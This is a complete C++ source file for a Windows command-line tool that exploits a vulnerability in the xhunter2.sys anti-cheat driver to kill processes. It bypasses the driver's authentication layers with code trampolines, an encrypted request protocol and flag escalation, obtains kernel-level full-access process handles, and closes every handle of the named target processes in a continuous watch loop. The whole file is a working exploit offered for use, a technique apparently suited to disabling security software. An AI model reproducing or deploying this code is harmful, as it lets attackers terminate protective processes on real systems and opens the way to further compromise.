#include <Windows.h>
#include <TlHelp32.h>
#include <winternl.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <functional>

namespace {
    // ─── Protocol constants (xhunter2.sys v2026.6.1.192, CVE-2026-15430) ─────────────
    // Transport: IRP_MJ_WRITE, 1184-byte LCG-XOR-encrypted frame. No \DosDevices\
    // symlink — the device is opened with NtCreateFile on the raw NT path with a
    // WBCT EA. All three auth layers (WBMF / WBCC / PID flag gate) are bypassed.
    // PoC: https://github.com/BlackSnufkin/AxHunter (axhunter_v2/src/{proto,session,wbmf,kill}.rs)
    //       https://blacksnufkin.github.io/posts/Hunting-the-Hunter-II/
    constexpr DWORD REQ_SZ    = 1184;
    constexpr DWORD RESP_SZ   = 786;
    constexpr DWORD SEED_KEY  = 0x41414141;
    constexpr DWORD MAGIC_XOR = 0x70506202;
    constexpr DWORD OPCODE_OFF   = 36;
    constexpr DWORD RESP_PTR_OFF = 40;
    constexpr DWORD WBCC_OFF     = 48;
    constexpr DWORD WBCC_LEN     = 536;
    constexpr DWORD ARG_OFF      = 584;

    constexpr DWORD CMD_REGISTER       = 777;   // register own PID → flags |= 0x80000000
    constexpr DWORD CMD_FLAG_30        = 779;   // side-effect: flags |= 0x40000000
    constexpr DWORD CMD_SET_FLAGS      = 775;   // (flags & 0xFFFF0000) | 0x0008 → gate 0x80000008
    constexpr DWORD CMD_OPEN_PROC      = 785;   // kernel-minted PROCESS_ALL_ACCESS handle
    constexpr DWORD CMD_QUERY_PROC     = 791;   // ProcessHandleInformation (51) snapshot
    constexpr DWORD CMD_HANDLE_STOMP   = 800;   // ObSetHandleAttributes(KernelMode) + ZwClose
    constexpr DWORD PROC_ALL_ACCESS          = 0x1FFFFF;
    constexpr DWORD PROCESS_HANDLE_INFORMATION = 51;
    constexpr DWORD HANDLE_ENTRY_SIZE        = 40;

    constexpr DWORD STATUS_INFO_LENGTH_MISMATCH = 0xC0000004;

    constexpr const wchar_t* DEFAULT_DEVICE = L"\\Device\\xhunter2";

    // WBMF module (wbmf_module.dll, Wellbia-signed, from AxHunter repo)
    constexpr SIZE_T WBMF_MAGIC_OFF = 0x290A0;  // "WBMF" magic inside the mapped PE
    constexpr SIZE_T TRAMP_OPEN_OFF = 0x500;    // FF 25 <abs64> → open_worker
    constexpr SIZE_T TRAMP_KILL_OFF = 0x520;    // FF 25 <abs64> → kill_worker

    // WBCT EA blob: 13-byte EA header + 536-byte value
    constexpr DWORD WBCT_VAL = 536;
    constexpr DWORD EA_HDR   = 13;
    constexpr DWORD EA_TOTAL = EA_HDR + WBCT_VAL; // 549

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }

    void putU16(unsigned char* base, SIZE_T off, WORD v) { memcpy(base + off, &v, sizeof v); }
    void putU32(unsigned char* base, SIZE_T off, DWORD v) { memcpy(base + off, &v, sizeof v); }
    void putU64(unsigned char* base, SIZE_T off, ULONGLONG v) { memcpy(base + off, &v, sizeof v); }
    DWORD getU32(const unsigned char* base, SIZE_T off) { DWORD v; memcpy(&v, base + off, sizeof v); return v; }
    ULONGLONG getU64(const unsigned char* base, SIZE_T off) { ULONGLONG v; memcpy(&v, base + off, sizeof v); return v; }

    // ─── LCG-XOR frame encryption (bytes [36..]) ──────────────────────────────────────
    void frameEncrypt(unsigned char* buf) {
        DWORD sk = getU32(buf, 32);
        DWORD s = 1864026567u - 1640531535u * (sk ^ 0x7B85F243u);
        for (DWORD i = 36; i < REQ_SZ; ++i) {
            s = 1664525u * s + 1013904223u;
            buf[i] ^= (unsigned char)((s >> 23) & 0xFF);
        }
    }

    void respDecrypt(unsigned char* buf) {
        DWORD s = 1864026567u - 1640531535u * (SEED_KEY ^ 0x847A0DBCu);
        for (DWORD i = 36; i < RESP_SZ; ++i) {
            s = 1664525u * s + 1013904223u;
            buf[i] ^= (unsigned char)((s >> 23) & 0xFF);
        }
    }

    // Layer 2 — per-request WBCC blob (version=1, chain count at +24 stays 0
    // so the cert-chain iterator returns success immediately).
    void makeWbcc(unsigned char* wbcc, ULONGLONG peBase) {
        memset(wbcc, 0, WBCC_LEN);
        memcpy(wbcc, "WBCC", 4);
        putU16(wbcc, 4, WBCC_LEN);   // size
        putU16(wbcc, 6, 1);          // version
        putU64(wbcc, 16, peBase);    // PE base for the WBMF re-verification
    }

    struct CmdResult {
        LONG status;
        ULONGLONG value;
    };

    /// Send one xhunter2 command inside a 1184-byte encrypted frame.
    CmdResult sendCmd(HANDLE dev, DWORD opcode, const unsigned char* wbcc,
                      const std::function<void(unsigned char*)>& fill) {
        std::vector<unsigned char> resp(RESP_SZ, 0);
        std::vector<unsigned char> req(REQ_SZ, 0);

        putU32(req.data(), 24, REQ_SZ);                  // length sentinel
        putU32(req.data(), 28, MAGIC_XOR ^ SEED_KEY);    // magic
        putU32(req.data(), 32, SEED_KEY);                // seed key
        putU32(req.data(), OPCODE_OFF, opcode);
        putU64(req.data(), RESP_PTR_OFF, (ULONGLONG)(uintptr_t)resp.data());
        memcpy(req.data() + WBCC_OFF, wbcc, WBCC_LEN);
        fill(req.data());
        frameEncrypt(req.data());

        CmdResult r = { -1, 0 };
        DWORD written = 0;
        if (!WriteFile(dev, req.data(), REQ_SZ, &written, nullptr)) {
            return r;
        }
        respDecrypt(resp.data());
        r.status = (LONG)getU32(resp.data(), 36);        // NTSTATUS @ +0x24
        r.value  = getU64(resp.data(), 40);              // value    @ +0x28
        return r;
    }

    // ─── WBMF PE mapping ──────────────────────────────────────────────────────────────
    /// Flat-map the WBMF PE at its preferred base. Returns 0 on failure.
    ULONGLONG mapWbmf(const std::vector<unsigned char>& data, DWORD& outSoi) {
        if (data.size() < 0x40) return 0;
        DWORD lfanew = getU32(data.data(), 0x3C);
        if ((SIZE_T)lfanew + 0x60 > data.size() || memcmp(data.data() + lfanew, "PE\0\0", 4) != 0) {
            return 0;
        }
        ULONGLONG imgBase = getU32(data.data(), (SIZE_T)lfanew + 52);
        DWORD soi = getU32(data.data(), (SIZE_T)lfanew + 84);
        if (soi == 0 || soi > 0x10000000) return 0;

        LPVOID base = VirtualAlloc((LPVOID)imgBase, soi, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!base) {
            base = VirtualAlloc(nullptr, soi, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        }
        if (!base) return 0;

        SIZE_T copyLen = (data.size() < (SIZE_T)soi) ? data.size() : (SIZE_T)soi;
        memcpy(base, data.data(), copyLen);

        if ((SIZE_T)soi <= WBMF_MAGIC_OFF + 4 ||
            memcmp((BYTE*)base + WBMF_MAGIC_OFF, "WBMF", 4) != 0) {
            VirtualFree(base, 0, MEM_RELEASE);
            return 0;   // WBMF magic not found — module corrupt
        }
        outSoi = soi;
        return (ULONGLONG)base;
    }

    /// 14-byte absolute-indirect JMP: FF 25 00 00 00 00 <abs64 target>
    void installTrampoline(ULONGLONG peBase, SIZE_T offset, ULONGLONG target) {
        unsigned char tramp[14] = { 0 };
        tramp[0] = 0xFF;
        tramp[1] = 0x25;
        putU64(tramp, 6, target);
        memcpy((BYTE*)peBase + offset, tramp, 14);
    }

    void setPageRx(ULONGLONG peBase, DWORD soi) {
        DWORD old = 0;
        VirtualProtect((LPVOID)peBase, soi, PAGE_EXECUTE_READ, &old);
    }

    void setPageRw(ULONGLONG peBase, DWORD soi) {
        DWORD old = 0;
        VirtualProtect((LPVOID)peBase, soi, PAGE_READWRITE, &old);
    }

    // NtCreateFile signature follows winternl.h; resolved via GetProcAddress
    // (ntdll is not in MinGW's implicit link set).
    typedef NTSTATUS (NTAPI *NtCreateFileFn)(PHANDLE FileHandle, ACCESS_MASK DesiredAccess,
                                             POBJECT_ATTRIBUTES ObjectAttributes,
                                             PIO_STATUS_BLOCK IoStatusBlock,
                                             PLARGE_INTEGER AllocationSize,
                                             ULONG FileAttributes, ULONG ShareAccess,
                                             ULONG CreateDisposition, ULONG CreateOptions,
                                             PVOID EaBuffer, ULONG EaLength);
    static NtCreateFileFn g_ntCreateFile = nullptr;

    static NtCreateFileFn loadNtCreateFile() {
        NtCreateFileFn fn = nullptr;
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        FARPROC p = ntdll ? GetProcAddress(ntdll, "NtCreateFile") : nullptr;
        if (p != nullptr) memcpy(&fn, &p, sizeof fn); // avoids -Wcast-function-type
        return fn;
    }

    // ─── Device open (must run from a thread whose Win32StartAddress is in the PE) ────
    struct OpenArgs {
        unsigned char* eaBuf;
        DWORD eaLen;
        wchar_t* pathBuf;
        USHORT pathLen;
    };
    static OpenArgs g_openArgs;
    static LONG g_openStatus = LONG_MIN;
    static HANDLE g_devHandle = 0;

    static DWORD WINAPI openWorker(LPVOID) {
        const OpenArgs* a = &g_openArgs;
        UNICODE_STRING us;
        us.Length = a->pathLen;
        us.MaximumLength = a->pathLen;
        us.Buffer = a->pathBuf;
        OBJECT_ATTRIBUTES oa;
        oa.Length = sizeof(OBJECT_ATTRIBUTES);
        oa.RootDirectory = 0;
        oa.ObjectName = &us;
        oa.Attributes = 0x40;   // OBJ_CASE_INSENSITIVE
        oa.SecurityDescriptor = nullptr;
        oa.SecurityQualityOfService = nullptr;
        IO_STATUS_BLOCK iosb;
        iosb.Status = 0;
        iosb.Information = 0;
        HANDLE h = 0;
        if (g_ntCreateFile == nullptr) {
            g_openStatus = 0xC0000139; // STATUS_NOT_SUPPORTED
            return 0;
        }
        // NtCreateFile(\Device\xhunter2, 0xC0100000, FILE_OPEN, options 0x20, EA=WBCT)
        NTSTATUS st = g_ntCreateFile(&h, 0xC0100000u, &oa, &iosb, nullptr, 0, 0, 1u, 0x20u,
                                     a->eaBuf, a->eaLen);
        g_devHandle = h;
        g_openStatus = st;
        return 0;
    }

    /// Build the 549-byte WBCT EA: header { +5 type=4, +6 len=536, +8 "WBCT\0" }
    /// + value { "WBCT", 536, count=2, pe_base, pe_base }.
    std::vector<unsigned char> buildEa(ULONGLONG peBase) {
        std::vector<unsigned char> ea(EA_TOTAL, 0);
        ea[5] = 4;
        putU16(ea.data(), 6, WBCT_VAL);
        memcpy(ea.data() + 8, "WBCT\0", 5);
        unsigned char* w = ea.data() + EA_HDR;
        memcpy(w, "WBCT", 4);
        putU16(w, 4, WBCT_VAL);
        putU16(w, 6, 2);
        putU64(w, 16, peBase);
        putU64(w, 24, peBase);
        return ea;
    }

    // ─── Kill sequence (must run from a thread whose Win32StartAddress is in the PE) ──
    struct KillArgs {
        HANDLE dev;
        ULONGLONG peBase;
        DWORD ourPid;
        DWORD targetPid;
    };
    static KillArgs g_killArgs;
    static LONG g_killStatus = LONG_MIN;

    static DWORD WINAPI killWorker(LPVOID) {
        KillArgs a = g_killArgs;
        unsigned char wbcc[WBCC_LEN];
        makeWbcc(wbcc, a.peBase);

        // Layer 3 — PID flag gate escalation: 777 → 779 → 775 (flags → 0xC0000008).
        CmdResult r777 = sendCmd(a.dev, CMD_REGISTER, wbcc, [](unsigned char*) {});
        printf("[+] cmd 777  register pid=0x%lx  NTSTATUS 0x%08lX\n",
               a.ourPid, (unsigned)(DWORD)r777.status);

        unsigned char userBuf[64] = { 0 };
        CmdResult r779 = sendCmd(a.dev, CMD_FLAG_30, wbcc, [&](unsigned char* p) {
            putU64(p, ARG_OFF, (ULONGLONG)(uintptr_t)userBuf);
            putU32(p, ARG_OFF + 8, 64);
        });
        printf("[+] cmd 779  set bit30  NTSTATUS 0x%08lX\n", (unsigned)(DWORD)r779.status);

        CmdResult r775 = sendCmd(a.dev, CMD_SET_FLAGS, wbcc, [&](unsigned char* p) {
            putU32(p, ARG_OFF, a.ourPid);
            putU32(p, ARG_OFF + 4, 8);
        });
        printf("[+] cmd 775  gate open  NTSTATUS 0x%08lX\n", (unsigned)(DWORD)r775.status);
        if (r775.status != 0) {
            g_killStatus = -1;
            return 1;
        }

        // cmd 785 — kernel-minted PROCESS_ALL_ACCESS handle on the target.
        CmdResult r785 = sendCmd(a.dev, CMD_OPEN_PROC, wbcc, [&](unsigned char* p) {
            putU32(p, ARG_OFF, a.targetPid);
            putU32(p, ARG_OFF + 4, PROC_ALL_ACCESS);
        });
        printf("[+] cmd 785  KernelMode handle  pid=%lu  handle=0x%llX  NTSTATUS 0x%08lX\n",
               a.targetPid, (unsigned long long)r785.value, (unsigned)(DWORD)r785.status);
        if (r785.status != 0 || r785.value == 0) {
            g_killStatus = r785.status;
            return 1;
        }
        const ULONGLONG procHandle = r785.value;

        // cmd 791 — snapshot of the target's handle table (ProcessHandleInformation=51).
        std::vector<ULONGLONG> handles;
        SIZE_T bufSize = 0x10000;
        for (;;) {
            std::vector<unsigned char> outBuf(bufSize, 0);
            CmdResult r = sendCmd(a.dev, CMD_QUERY_PROC, wbcc, [&](unsigned char* p) {
                putU64(p, ARG_OFF, procHandle);
                putU32(p, ARG_OFF + 8, PROCESS_HANDLE_INFORMATION);
                putU64(p, ARG_OFF + 12, (ULONGLONG)(uintptr_t)outBuf.data());
                putU32(p, ARG_OFF + 16, (DWORD)bufSize);
            });
            if ((DWORD)r.status == STATUS_INFO_LENGTH_MISMATCH) {
                SIZE_T grown = (SIZE_T)(DWORD)r.value + 0x1000;
                if (grown < bufSize * 2) grown = bufSize * 2;
                bufSize = grown;
                continue;
            }
            if (r.status != 0) break;
            if (outBuf.size() >= 16) {
                const SIZE_T count = (SIZE_T)getU64(outBuf.data(), 0);
                for (SIZE_T i = 0; i < count; ++i) {
                    const SIZE_T off = 16 + i * HANDLE_ENTRY_SIZE;
                    if (off + HANDLE_ENTRY_SIZE > outBuf.size()) break;
                    handles.push_back(getU64(outBuf.data(), off)); // handle @ entry+0
                }
            }
            break;
        }
        if (handles.empty()) {
            printf("[-] cmd 791: no handles in target PID %lu\n", a.targetPid);
            g_killStatus = -1;
            return 1;
        }
        printf("[+] cmd 791  %zu handles in target\n", handles.size());

        // cmd 800 — handle stomp across the whole table.
        SIZE_T sent = 0, ok = 0;
        for (ULONGLONG hval : handles) {
            CmdResult r = sendCmd(a.dev, CMD_HANDLE_STOMP, wbcc, [&](unsigned char* p) {
                putU64(p, ARG_OFF, procHandle);
                putU64(p, ARG_OFF + 8, hval);
            });
            ++sent;
            if (r.status == 0) ++ok;
        }
        printf("[+] cmd 800  %zu sent  %zu closed\n", sent, ok);
        g_killStatus = 0;
        return 0;
    }

    /// Load a whole file into memory.
    bool readWholeFile(const std::wstring& path, std::vector<unsigned char>& out) {
        HANDLE hFile = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                                   OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hFile == INVALID_HANDLE_VALUE) return false;
        DWORD size = GetFileSize(hFile, nullptr);
        if (size == INVALID_FILE_SIZE || size == 0) { CloseHandle(hFile); return false; }
        out.resize(size);
        DWORD read = 0;
        BOOL ok = ReadFile(hFile, out.data(), size, &read, nullptr);
        CloseHandle(hFile);
        if (!ok || read != size) { out.clear(); return false; }
        return true;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    // The PoC embeds wbmf_module.dll (include_bytes!); we load it from disk —
    // next to this tool, falling back to the current working directory.
    std::vector<unsigned char> wbmfData;
    {
        std::wstring dllPath = L"wbmf_module.dll";
        wchar_t exePath[MAX_PATH] = { 0 };
        if (GetModuleFileNameW(nullptr, exePath, MAX_PATH) > 0) {
            const wchar_t* slash = wcsrchr(exePath, L'\\');
            if (slash != nullptr) {
                std::wstring dir(exePath, slash - exePath);
                dir += L"\\wbmf_module.dll";
                if (GetFileAttributesW(dir.c_str()) != INVALID_FILE_ATTRIBUTES) {
                    dllPath = dir;
                }
            }
        }
        if (!readWholeFile(dllPath, wbmfData)) {
            printf("[-] wbmf_module.dll not found (looked next to the tool and in the CWD).\n");
            printf("    Place Wellbia's WBMF module from the AxHunter repo here:\n");
            printf("        https://github.com/BlackSnufkin/AxHunter/blob/main/axhunter_v2/src/wbmf_module.dll\n");
            return;
        }
    }

    DWORD soi = 0;
    ULONGLONG peBase = mapWbmf(wbmfData, soi);
    if (peBase == 0) {
        printf("[-] WBMF PE mapping failed (bad PE, base unavailable or WBMF magic missing at +0x290A0)\n");
        return;
    }
    printf("[+] wbmf_module.dll  mapped @ 0x%llX  size=0x%X  WBMF @ 0x%llX\n",
           (unsigned long long)peBase, soi, (unsigned long long)(peBase + WBMF_MAGIC_OFF));

    // Layer 1 — WBMF: every driver call must come from a thread whose
    // Win32StartAddress lies inside the mapped, Wellbia-signed PE.
    installTrampoline(peBase, TRAMP_OPEN_OFF, (ULONGLONG)(uintptr_t)openWorker);
    printf("[+] trampoline  0x%llX -> open_worker\n", (unsigned long long)(peBase + TRAMP_OPEN_OFF));

    std::vector<unsigned char> ea = buildEa(peBase);
    std::vector<wchar_t> pathW(DEFAULT_DEVICE, DEFAULT_DEVICE + wcslen(DEFAULT_DEVICE));
    g_openArgs.eaBuf = ea.data();
    g_openArgs.eaLen = (DWORD)ea.size();
    g_openArgs.pathBuf = pathW.data();
    g_openArgs.pathLen = (USHORT)(pathW.size() * 2);

    g_ntCreateFile = loadNtCreateFile();
    if (g_ntCreateFile == nullptr) {
        printf("[-] NtCreateFile not resolved from ntdll.dll\n");
        VirtualFree((LPVOID)peBase, 0, MEM_RELEASE);
        return;
    }

    setPageRx(peBase, soi);
    HANDLE th = CreateThread(nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(reinterpret_cast<BYTE*>(peBase) + TRAMP_OPEN_OFF),
        nullptr, 1 /*THREAD_CREATE_RUN_IMMEDIATELY*/, nullptr);
    if (th == nullptr) {
        setPageRw(peBase, soi);
        printf("[-] CreateThread(open_worker) failed. Error: %lu\n", GetLastError());
        return;
    }
    WaitForSingleObject(th, INFINITE);
    CloseHandle(th);
    setPageRw(peBase, soi);

    if (g_openStatus != 0 || g_devHandle == 0) {
        printf("[-] NtCreateFile(%ls) failed  NTSTATUS 0x%08lX\n",
               DEFAULT_DEVICE, (unsigned)(DWORD)g_openStatus);
        printf("    Driver must be loaded first (xhunter2.sys ships with 2026 XIGNCODE3 titles,\n");
        printf("    e.g. start a protected game, or sc create/start xhunter2 yourself).\n");
        VirtualFree((LPVOID)peBase, 0, MEM_RELEASE);
        return;
    }
    printf("[+] NtCreateFile  %ls  handle=0x%llX  NTSTATUS 0x%08lX\n",
           DEFAULT_DEVICE, (unsigned long long)(ULONGLONG)(ULONG_PTR)g_devHandle, 0u);

    installTrampoline(peBase, TRAMP_KILL_OFF, (ULONGLONG)(uintptr_t)killWorker);
    printf("[+] trampoline  0x%llX -> kill_worker\n", (unsigned long long)(peBase + TRAMP_KILL_OFF));

    const DWORD ourPid = GetCurrentProcessId();
    printf("[+] our pid ....... %lu\n", ourPid);
    printf("[+] Connected to driver. Monitoring for processes...\n");

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Kill sequence for PID %lu...\n", pid);
            g_killArgs.dev = g_devHandle;
            g_killArgs.peBase = peBase;
            g_killArgs.ourPid = ourPid;
            g_killArgs.targetPid = pid;

            setPageRx(peBase, soi);
            HANDLE th2 = CreateThread(nullptr, 0,
                reinterpret_cast<LPTHREAD_START_ROUTINE>(reinterpret_cast<BYTE*>(peBase) + TRAMP_KILL_OFF),
                nullptr, 1 /*THREAD_CREATE_RUN_IMMEDIATELY*/, nullptr);
            if (th2 == nullptr) {
                setPageRw(peBase, soi);
                printf("[-] CreateThread(kill_worker) failed. Error: %lu\n", GetLastError());
                continue;
            }
            WaitForSingleObject(th2, INFINITE);
            CloseHandle(th2);
            setPageRw(peBase, soi);

            if (g_killStatus == 0) {
                printf("[+] PID %lu terminated (handle stomp complete)\n", pid);
            } else {
                printf("[-] kill failed for PID %lu  NTSTATUS 0x%08lX\n",
                       pid, (unsigned)(DWORD)g_killStatus);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
